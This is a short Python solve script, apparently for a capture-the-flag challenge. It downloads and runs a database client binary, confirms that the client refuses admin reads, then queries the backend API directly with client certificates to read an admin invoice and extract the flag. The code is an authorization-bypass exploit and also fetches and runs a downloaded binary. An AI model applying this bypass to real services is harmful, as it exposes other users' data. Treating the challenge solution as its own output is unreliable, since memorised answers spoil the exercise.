#!/usr/bin/env python3

import json
import re
import stat
import subprocess
import sys
import tempfile
from pathlib import Path

import requests


FLAG_RE = re.compile(r"FLAG\{[^}]+\}")


def main() -> int:
    config_path = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).with_name("config.json")
    config = json.loads(config_path.read_text(encoding="utf-8"))
    solve_dir = config_path.parent
    cert = (str(solve_dir / "client.crt"), str(solve_dir / "client.key"))
    verify = str(solve_dir / "ca.crt")
    try:
        with tempfile.TemporaryDirectory() as tmp_dir:
            binary_path = Path(tmp_dir) / "dbclient"

            response = requests.get(config["download_url"], timeout=10)
            response.raise_for_status()
            binary_path.write_bytes(response.content)
            binary_path.chmod(binary_path.stat().st_mode | stat.S_IXUSR)

            blocked = subprocess.run([str(binary_path), "read", "admin", "1"], capture_output=True, text=True, check=False)
            assert blocked.returncode != 0 and "permission denied" in blocked.stderr

            listed = requests.get(f"{config['api_url']}/invoices", params={"user": "admin"}, cert=cert, verify=verify, timeout=10)
            listed.raise_for_status()
            invoice_id = listed.json()[0]["id"]

            read = requests.get(f"{config['api_url']}/invoice", params={"user": "admin", "id": invoice_id}, cert=cert, verify=verify, timeout=10)
            read.raise_for_status()
            flag = FLAG_RE.search(read.json()["body"])
            assert flag is not None
            print(flag.group(0))
            return 0
    except (OSError, AssertionError, KeyError, IndexError, requests.RequestException, subprocess.SubprocessError) as exc:
        print(exc, file=sys.stderr)
        return 1


if __name__ == "__main__":
    raise SystemExit(main())
